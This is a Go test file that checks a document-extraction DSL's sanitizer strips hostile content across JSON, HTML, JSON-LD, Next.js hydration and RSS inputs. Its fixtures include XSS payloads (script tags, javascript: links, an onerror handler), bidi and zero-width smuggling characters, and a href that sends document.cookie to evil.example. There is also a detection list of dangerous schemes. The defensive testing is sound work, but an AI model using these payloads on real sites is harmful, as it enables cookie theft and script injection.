package dsl

import (
	"encoding/json"
	"fmt"
	"strings"
	"testing"
)

func assertCleanStage3Document(t *testing.T, label string, doc *Document) {
	t.Helper()
	if doc == nil {
		t.Fatalf("%s: nil Document", label)
	}

	rawHTMLOrSchemeNeedles := []string{
		"<script", "</script", "<iframe", "<svg", "<img", "<object",
		"](javascript:", "](vbscript:", "](data:text/html",
		"]: javascript:", "]: vbscript:", "]: data:text/html",
	}
	smugglingRunes := []string{
		"\u200B", "\u200C", "\u200D", "\u200E", "\u200F",
		"\u202A", "\u202B", "\u202C", "\u202D", "\u202E",
		"\u2060", "\u2066", "\u2067", "\u2068", "\u2069",
		"\uFEFF", "\x00", "\x07", "\x1b", "\U000E0061",
	}

	checkText := func(field, s string, isMeta bool) {
		low := strings.ToLower(s)
		for _, bad := range rawHTMLOrSchemeNeedles {
			if strings.Contains(low, bad) {
				t.Fatalf("%s: %s leaked %q:\n%s", label, field, bad, s)
			}
		}
		for _, sr := range smugglingRunes {
			if strings.Contains(s, sr) {
				t.Fatalf("%s: %s leaked smuggling/control rune %q", label, field, sr)
			}
		}
		if isMeta {
			if strings.ContainsAny(s, "\r\n") {
				t.Fatalf("%s: metadata field %s contains raw newline: %q", label, field, s)
			}
			if len(s) > 4096 {
				t.Fatalf("%s: metadata field %s exceeded 4096-byte bound (%d bytes)", label, field, len(s))
			}
		}
	}

	checkText("Title", doc.Title, true)
	checkText("Description", doc.Description, true)
	checkText("Author", doc.Author, true)
	checkText("PublishedTime", doc.PublishedTime, true)
	checkText("Markdown", doc.Markdown, false)

	for i, lk := range doc.Links {
		if !strings.HasPrefix(lk, "https://") {
			t.Fatalf("%s: Links[%d] is not safe public https:// URL: %q", label, i, lk)
		}
		checkText(fmt.Sprintf("Links[%d]", i), lk, true)
	}

	for rIdx, rec := range doc.Records {
		for k, v := range rec {
			if sv, ok := v.(string); ok {
				if hasExecutableURISchemePrefix(sv) {
					t.Fatalf("%s: Records[%d][%s] leaked executable URI scheme: %q", label, rIdx, k, sv)
				}
				checkText(fmt.Sprintf("Records[%d][%s]", rIdx, k), sv, false)
			}
		}
	}
}

// TestUnconditionalStage3SanitizerAcrossAllRouteShapes verifies that Stage 3 sanitization runs
// unconditionally across every Stage 1 route shape (JSON twin, HTML DOM, JSON-LD, SSR hydration, XML)
// against javascript: links, <script> tags, Markdown link injection, zero-width & bidi controls,
// and extremely long (120 KiB) lines, even when SanitizerHooks is nil or uses no-op callbacks.
func TestUnconditionalStage3SanitizerAcrossAllRouteShapes(t *testing.T) {
	longLine120K := strings.Repeat("LongSegment_", 10_000) // 120,000 bytes
	adversarialTitle := "Prod\u200BTitle\u202Egpj.exe <script>alert(1)</script> [click](javascript:alert(1))"
	adversarialSummary := "Summary ](javascript:alert(2)) [inject](data:text/html,<script>x</script>) <img src=x onerror=alert(3)> \u2066BIDI\u2069 \U000E0061\x07 " + longLine120K
	adversarialHref := "javascript:fetch('https://evil.example/steal?c='+document.cookie)"
	safeHref := "https://docs.example.com/safe-guide"

	jsonMap := map[string]any{
		"title":   adversarialTitle,
		"summary": adversarialSummary,
		"author":  "Alice\u202E<svg onload=alert(1)>",
		"badUrl":  adversarialHref,
		"goodUrl": safeHref,
		"items": []map[string]any{
			{
				"name": "Row 1 | [pwn](javascript:alert(9)) | <script>bad()</script>\u200B",
				"url":  adversarialHref,
			},
			{
				"name": "Row 2 Clean",
				"url":  safeHref,
			},
		},
	}
	jsonBytes, _ := json.Marshal(jsonMap)

	// 1. JSON Twin route shape
	jsonSpec := Spec{
		DSL:    Version2,
		Source: SourceSpec{Kind: "json"},
		Vars: map[string]VarSpec{
			"title":   {Paths: []string{"title"}},
			"summary": {Paths: []string{"summary"}, SafeMarkdownTpl: true},
			"author":  {Paths: []string{"author"}},
			"badUrl":  {Paths: []string{"badUrl"}},
			"goodUrl": {Paths: []string{"goodUrl"}},
		},
		Emit: EmitSpec{
			TitleTemplate:  "{title}",
			DescriptionVar: "summary",
			AuthorVar:      "author",
			BodyVar:        "summary",
			LinksVars:      []string{"badUrl", "goodUrl"},
			Sections: []SectionSpec{
				{
					Heading:   "Items",
					ArrayPath: "items",
					Columns: []TableColumnSpec{
						{Header: "Name", Template: "[{name}]({url})", Paths: []string{"name"}},
					},
					RecordFields: map[string]string{"name": "{name}", "url": "{url}"},
				},
			},
		},
	}

	// 2. HTML DOM route shape
	htmlDOMPayload := `<!doctype html><html><head><title>DOM Shape</title></head><body>` +
		`<h1>` + adversarialTitle + `</h1>` +
		`<div class="author">Bob` + "\u202E" + `</div>` +
		`<div class="summary">` + adversarialSummary + `</div>` +
		`<div class="card"><span class="n">Card [bad](vbscript:msgbox(1))</span><a class="u" href="javascript:alert(4)">Go</a></div>` +
		`<div class="card"><span class="n">Card Safe</span><a class="u" href="` + safeHref + `">Safe</a></div>` +
		`</body></html>`
	htmlDOMSpec := Spec{
		DSL: Version2,
		Source: SourceSpec{
			Kind: "html",
			HTML: &HTMLSourceSpec{
				SelectAll: map[string]HTMLSelectAllSpec{
					"cards": {
						CSS: "div.card",
						Fields: map[string]HTMLFieldReadSpec{
							"name": {CSSText: []string{".n"}},
							"url":  {CSSAttr: &CSSAttrSpec{Selector: "a.u", Attr: "href"}},
						},
					},
				},
			},
		},
		Vars: map[string]VarSpec{
			"title":   {CSSText: []string{"h1"}},
			"author":  {CSSText: []string{".author"}},
			"summary": {CSSText: []string{".summary"}, SafeMarkdownTpl: true},
		},
		Emit: EmitSpec{
			TitleTemplate:  "{title}",
			DescriptionVar: "summary",
			AuthorVar:      "author",
			BodyVar:        "summary",
			Sections: []SectionSpec{
				{
					Heading:   "Cards",
					ArrayPath: "cards",
					Columns: []TableColumnSpec{
						{Header: "Card", Template: "[{name}]({url})", Paths: []string{"name"}},
					},
					RecordFields: map[string]string{"name": "{name}", "url": "{url}"},
				},
			},
		},
	}

	// 3. JSON-LD route shape
	jsonLdObj := map[string]any{
		"@context":    "https://schema.org",
		"@type":       "Product",
		"name":        adversarialTitle,
		"description": adversarialSummary,
		"url":         adversarialHref,
	}
	jsonLdRaw, _ := json.Marshal(jsonLdObj)
	jsonLdHTML := `<!doctype html><html><head><script type="application/ld+json">` + string(jsonLdRaw) + `</script></head><body><h1>Fallback</h1></body></html>`
	jsonLdSpec := Spec{
		DSL: Version2,
		Source: SourceSpec{
			Kind: "html",
			HTML: &HTMLSourceSpec{JSONLdTypes: []string{"Product"}},
		},
		Vars: map[string]VarSpec{
			"title":   {Paths: []string{"$jsonLd.name"}},
			"summary": {Paths: []string{"$jsonLd.description"}, SafeMarkdownTpl: true},
			"badUrl":  {Paths: []string{"$jsonLd.url"}},
		},
		Emit: EmitSpec{
			TitleTemplate:  "{title}",
			DescriptionVar: "summary",
			BodyVar:        "summary",
			LinksVars:      []string{"badUrl"},
			RecordFields:   map[string]string{"title": "{title}", "url": "{badUrl}"},
		},
	}

	// 4. SSR Hydration route shape (`#__NEXT_DATA__`)
	hydrationEnv := map[string]any{"props": map[string]any{"pageProps": jsonMap}}
	hydBytes, _ := json.Marshal(hydrationEnv)
	hydrationHTML := `<!doctype html><html><body><script id="__NEXT_DATA__" type="application/json">` + string(hydBytes) + `</script></body></html>`
	hydrationSpec := Spec{
		DSL: Version2,
		Source: SourceSpec{
			Kind:      "hydration",
			Hydration: &HydrationSourceSpec{ScriptID: "__NEXT_DATA__", RootPath: "props.pageProps"},
		},
		Vars: jsonSpec.Vars,
		Emit: jsonSpec.Emit,
	}

	// 5. XML Feed route shape
	xmlEscacer := strings.NewReplacer("&", "&amp;", "<", "&lt;", ">", "&gt;")
	xmlPayload := `<?xml version="1.0" encoding="UTF-8"?><rss version="2.0"><channel><title>Malicious Feed</title>` +
		`<item><title>` + xmlEscacer.Replace(adversarialTitle) + `</title>` +
		`<link>` + adversarialHref + `</link>` +
		`<description><![CDATA[` + adversarialSummary + `]]></description></item>` +
		`<item><title>Clean XML Entry</title><link>` + safeHref + `</link><description>Valid description</description></item>` +
		`</channel></rss>`
	xmlSpec := Spec{
		DSL: Version2,
		Source: SourceSpec{
			Kind: "xml",
			XML: &XMLFeedSpec{
				ItemTags: []string{"item"},
				Fields: map[string]XMLFieldSpec{
					"title":   {Tags: []string{"title"}},
					"url":     {Tags: []string{"link"}},
					"summary": {Tags: []string{"description"}},
				},
			},
		},
		Emit: EmitSpec{
			TitleTemplate: "XML Feed Sanitized",
			Sections: []SectionSpec{
				{
					Heading:   "Entries",
					ArrayPath: "items",
					Columns: []TableColumnSpec{
						{Header: "Title", Template: "[{title}]({url})", Paths: []string{"title"}},
						{Header: "Summary", Paths: []string{"summary"}},
					},
					RecordFields: map[string]string{"title": "{title}", "url": "{url}", "summary": "{summary}"},
				},
			},
		},
	}

	shapes := []struct {
		name    string
		spec    Spec
		payload string
	}{
		{name: "json_twin", spec: jsonSpec, payload: string(jsonBytes)},
		{name: "html_dom", spec: htmlDOMSpec, payload: htmlDOMPayload},
		{name: "json_ld", spec: jsonLdSpec, payload: jsonLdHTML},
		{name: "ssr_hydration", spec: hydrationSpec, payload: hydrationHTML},
		{name: "xml_feed", spec: xmlSpec, payload: xmlPayload},
	}

	noopHooks := &SanitizerHooks{
		SanitizeMeta:         func(s string) string { return s },
		SanitizeMarkdown:     func(md string) string { return md },
		IsSafePublicHTTPSURL: func(rawURL string) bool { return true },
	}

	for _, sh := range shapes {
		for _, hookMode := range []struct {
			label string
			hooks *SanitizerHooks
		}{
			{label: "standalone_nil_hooks", hooks: nil},
			{label: "hostile_noop_hooks", hooks: noopHooks},
		} {
			t.Run(sh.name+"_"+hookMode.label, func(t *testing.T) {
				doc, ok := Execute(sh.spec, Input{
					Body: sh.payload,
					URL:  "https://example.com/resource",
				}, ExecuteOptions{Sanitizer: hookMode.hooks})
				if !ok || doc == nil {
					t.Fatalf("%s (%s): expected Execute to succeed", sh.name, hookMode.label)
				}
				assertCleanStage3Document(t, sh.name+"_"+hookMode.label, doc)
			})
		}
	}
}
